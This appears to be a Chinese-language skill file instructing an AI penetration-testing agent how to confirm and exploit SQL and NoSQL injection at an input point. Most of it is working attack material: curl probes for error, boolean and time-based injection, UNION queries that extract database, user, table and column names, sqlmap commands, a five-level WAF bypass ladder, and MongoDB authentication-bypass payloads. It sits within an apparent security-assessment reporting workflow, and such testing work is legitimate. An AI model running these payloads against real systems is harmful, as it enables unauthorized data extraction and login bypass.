---
name: web-injection-deep
description: 确认某个输入点是否存在 SQL/NoSQL 注入时调用。内含三级判定阈值、列数枚举到数据提取的完整命令、以及被过滤后的绕过阶梯——解决"试两下就判定不可注入"的问题。
---

# 注入类深挖（SQLi / NoSQL）

**适用**：你领到的意图指向一个具体输入点，要求判断它有没有注入、或已经把"疑似注入"作为线索。

**本 skill 的唯一目标**：给出**能证明或排除**注入的确定动作序列。不是"了解一下注入原理"，是照着跑。

---

## 一、判定纪律（先看这条，否则白跑）

| 规则 | 说明 |
|---|---|
| **时间盲必须 3 次取平均** | 单次 `SLEEP(5)` 返回 5.2s 不算证据——网络抖动也能做到。跑 3 次，平均 ≥4.5s 才算，同时用同样的 `SLEEP(0)` 做对照 |
| **布尔盲必须成对** | `AND 1=1` 与 `AND 1=2` 必须出现**稳定的响应差异**（长度、状态码、关键字）。只测一边=没测 |
| **报错必须看具体报错** | 只看到 500 不算。要看响应体里是否出现 `SQL syntax`、`ORA-`、`PostgreSQL`、`SQLite`、`ODBC` 等数据库特征串 |
| **一次失败不是结论** | 单次 payload 被过滤 → 进入第四节绕过阶梯，**至少走完 3 级**才允许写"不可注入" |
| **否定结论必须标 inferred** | 除非你已穷尽第四节全部阶梯且每级都有记录，否则 `record_fact` 的 `confidence` 只能是 `inferred` |

---

## 二、三级递进探测（按顺序，命中即停）

### Level 1 — 报错探测（最快，5 秒）

```bash
# 基线
curl -s -o /tmp/b.html -w "%{http_code} %{size_download}\n" "http://TARGET/path?id=1"
# 注入
curl -s -o /tmp/i.html -w "%{http_code} %{size_download}\n" "http://TARGET/path?id=1%27"
# 对比差异
diff <(head -50 /tmp/b.html) <(head -50 /tmp/i.html) | head -20
grep -oiE 'sql syntax|mysql|postgres|ora-[0-9]+|sqlite|odbc|unclosed quotation|xp_cmdshell' /tmp/i.html
```

**判定**：出现数据库报错关键字 → **确认存在**（报错注入），直接进第五节取证。
**无差异** → 进 Level 2。

试的字符依次：`'` → `"` → `)` → `\` → `;`

### Level 2 — 布尔盲（10 秒）

```bash
# 真条件
curl -s -o /tmp/t.html -w "TRUE  %{http_code} %{size_download}\n" "http://TARGET/path?id=1%20AND%201=1"
# 假条件
curl -s -o /tmp/f.html -w "FALSE %{http_code} %{size_download}\n" "http://TARGET/path?id=1%20AND%201=2"
# 必须两者有稳定差异
cmp -s /tmp/t.html /tmp/f.html && echo "无差异" || echo "有差异"
```

**判定**：`TRUE` 与 `FALSE` 的 size/状态码/关键字**稳定不同**（重复 2 次验证）→ **确认存在**（布尔盲注）。
数字型用 `id=1 AND 1=2`；字符型用 `id=1' AND '1'='2'-- -`；无差异 → Level 3。

### Level 3 — 时间盲（30 秒，最后手段）

```bash
# 对照：条件为假 + SLEEP(0)
for i in 1 2 3; do curl -s -o /dev/null -w "ctrl %{time_total}\n" "http://TARGET/path?id=1%20AND%20SLEEP(0)"; done
# 测试：条件为真 + SLEEP(5)
for i in 1 2 3; do curl -s -o /dev/null -w "test %{time_total}\n" "http://TARGET/path?id=1%20AND%20SLEEP(5)"; done
```

| 数据库 | payload |
|---|---|
| MySQL | `1 AND SLEEP(5)` · `1' AND SLEEP(5)-- -` |
| PostgreSQL | `1; SELECT pg_sleep(5)--` · `1 AND (SELECT 1 FROM pg_sleep(5))` |
| MSSQL | `1; WAITFOR DELAY '0:0:5'--` |
| SQLite | `1 AND (SELECT LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(300000000)))))` |
| Oracle | `1 AND 1=(SELECT COUNT(*) FROM ALL_USERS WHERE DBMS_PIPE.RECEIVE_MESSAGE('x',5)=1)` |

**判定**：test 组平均 ≥4.5s **且** ctrl 组平均 <1s → **确认存在**（时间盲注）。

---

## 三、确认后的升级路径

### 3.1 列数枚举（UNION 前必做）

```bash
# 从 1 递增，直到报错 → 上一轮的数字就是列数
for n in 1 2 3 4 5 6 7 8 9 10; do
  order=$(printf "%s," $(seq 1 $n) | sed 's/,$//')
  code=$(curl -s -o /dev/null -w "%{http_code}" "http://TARGET/path?id=1%20ORDER%20BY%20$n--%20-")
  echo "ORDER BY $n -> $code"
done
```

报错点前一个数字 = 列数。然后用 `UNION SELECT` 逐位找回显位：

```bash
curl -s "http://TARGET/path?id=-1%20UNION%20SELECT%201,2,3--%20-" | grep -oE '\b(1|2|3)\b'
```

### 3.2 数据提取（确认列数后）

```bash
# MySQL：库名 / 当前用户
curl -s "http://TARGET/path?id=-1%20UNION%20SELECT%201,database(),user()--%20-"
# 表名
curl -s "http://TARGET/path?id=-1%20UNION%20SELECT%201,group_concat(table_name),3%20FROM%20information_schema.tables%20WHERE%20table_schema=database()--%20-"
# 字段名（换 users 为实表名）
curl -s "http://TARGET/path?id=-1%20UNION%20SELECT%201,group_concat(column_name),3%20FROM%20information_schema.columns%20WHERE%20table_name=0x7573657273--%20-"
```

**注意**：这一步已经是"利用"，写回时用 `record_fact` 记提取到的库表信息（`confidence=observed`），`report_finding` 的证据用前面确认阶段的那次请求。

### 3.3 交给 sqlmap（确认存在后用，不要一开始就用）

```bash
# 存档请求（从 traffic 库或手工构造）
sqlmap -u "http://TARGET/path?id=1" --batch --level=3 --risk=2 --dbs
# POST
sqlmap -u "http://TARGET/api/filter" --data="cat=1&sort=2" --batch --dbs
# 带 cookie
sqlmap -u "http://TARGET/admin" --cookie="session=XXX" --batch --level=5 --dbs
# 已知 WAF 时上 tamper
sqlmap -u "http://TARGET/path?id=1" --batch --tamper=space2comment,between,randomcase --random-agent --dbs
```

---

## 四、绕过阶梯（被过滤时按级往下走，别停在第 1 级）

**这是本 skill 存在的核心理由。** 每一级都要记录"试了什么 → 结果如何"。

### 第 1 级 — 空格与注释变形
```sql
/**/代替空格     : 1'/**/AND/**/1=2-- -
换行代替空格     : 1'%0aAND%0a1=2-- -
制表符           : 1'%09AND%091=2-- -
注释闭合         : -- -   →  #   →  /*  */  →  --+
```

### 第 2 级 — 关键字规避
```sql
大小写混合       : SeLeCt / aNd / UnIoN
内联注释         : /*!50000SELECT*/  /  /*!UNION*/
双写             : SELSELECTECT / UNUNIONION
同义替换         : AND→&&  OR→||  =→LIKE  SUBSTRING→MID  SLEEP→BENCHMARK
```

### 第 3 级 — 编码逃逸
```
URL 编码一次     : %27
URL 编码两次     : %2527
Unicode          : %u0027 / %uff07
十六进制         : 0x27（字符值）/ 0x7573657273（字符串）
Base64（应用层） : 若参数本身就是 base64，先解码注入再编码回去
```

### 第 4 级 — 注入位置转移（参数被严格校验时）
```
Cookie           : Cookie: session=x' AND 1=2-- -
Header           : X-Forwarded-For / User-Agent / Referer / X-Real-IP
JSON 深层字段    : {"filter":{"name":"x' AND 1=2-- -"}}
数组/多值        : id=1&id=2  ·  id[]=1
排序/分页参数    : sort=id,(SELECT SLEEP(5))  ·  limit=1,1
路径段           : /api/user/1'/
```

### 第 5 级 — 传输层规避
```bash
# 分块传输绕 WAF
curl -H "Transfer-Encoding: chunked" ...
# HTTP/2 降级 / 大小写 Header
# 参数污染：同一参数多次出现，看后端取第几个
? id=1&id=1' AND 1=2-- -
# 改变 Content-Type：json ↔ form ↔ multipart
```

**阶梯纪律**：每级至少试 2 个变体；第 1–3 级全无反应才判"该参数难注入"，第 4–5 级在参数本身被强校验时必做。

---

## 五、NoSQL 注入（MongoDB 等，常被漏测）

```bash
# JSON body
{"username":{"$gt":""},"password":{"$gt":""}}
{"username":{"$regex":".*"},"password":{"$regex":".*"}}
{"$where":"this.username == this.password"}
{"username":{"$ne":null},"password":{"$ne":null}}
# query string（PHP 风格数组）
username[$ne]=invalid&password[$ne]=invalid
username[$regex]=.*&password[$regex]=.*
# 操作符注入
{"id":{"$in":["1","2","3"]}}
{"created":{"$gt":"2020-01-01"}}
```

**判定**：登录接口用 `{"$gt":""}` 后**绕过认证**（返回 token / 进入后台）→ 确认存在。
时间盲（MongoDB）：`{"$where":"sleep(5000) || true"}`，同样 3 次取平均。

---

## 六、取证与写回（ARTEX 必做）

确认存在后：

```
1. traffic_search(host="TARGET", body_contains="<你的特征 payload>")
2. traffic_get(<返回的 id>)  ← 逐条核实请求/响应
3. report_finding(
     vulnclass="sqli" 或 "nosqli",
     severity="critical"（能读库）/"high"（盲注）/ "medium"（仅报错）,
     summary="<位置> 的 <参数> 存在 <类型> 注入，可 <影响>",
     evidence="<请求行 + 关键响应片段>",
     intent_id=<当前意图>,
     asset_ids=[<资产 id>],
     traffic_refs=[{traffic_id:"<baseline>",role:"baseline"},{traffic_id:"<proof>",role:"proof"}]
   )
```

排除时（穷尽阶梯后）：

```
record_fact(
  summary="<位置> 的 <参数> 未发现注入",
  detail="试过：报错探测(x/y/z)、布尔(AND 1=1 vs 1=2 无差异)、时间盲(SLEEP 3次均值 0.3s vs 0.2s)；绕过：空格变形/大小写/双写/编码/Cookie/Header 共 N 种，均无异常响应",
  evidence="最后一条对照命令 + 输出",
  confidence="inferred",
  intent_id=<当前意图>
)
```

**注意**：`confidence` 只有在第四节五级阶梯全部走完且每级有记录时，才可以写 `observed`。

---

## 七、完成定义

- [ ] 三级递进（报错 / 布尔 / 时间盲）都试过，每级有命令与结果
- [ ] 若命中：完成列数枚举 → 至少提取一个可证明影响的字段（库名/user/表名）
- [ ] 若未命中：第四节绕过阶梯至少走完第 1–3 级，每级 ≥2 个变体
- [ ] 若参数来自 JSON / 登录接口：NoSQL 部分已试
- [ ] 确认的注入 → `report_finding` 带 `traffic_refs`（baseline + proof 至少两条）
- [ ] 排除的 → `record_fact` 带 `confidence=inferred` 与试过的手段清单
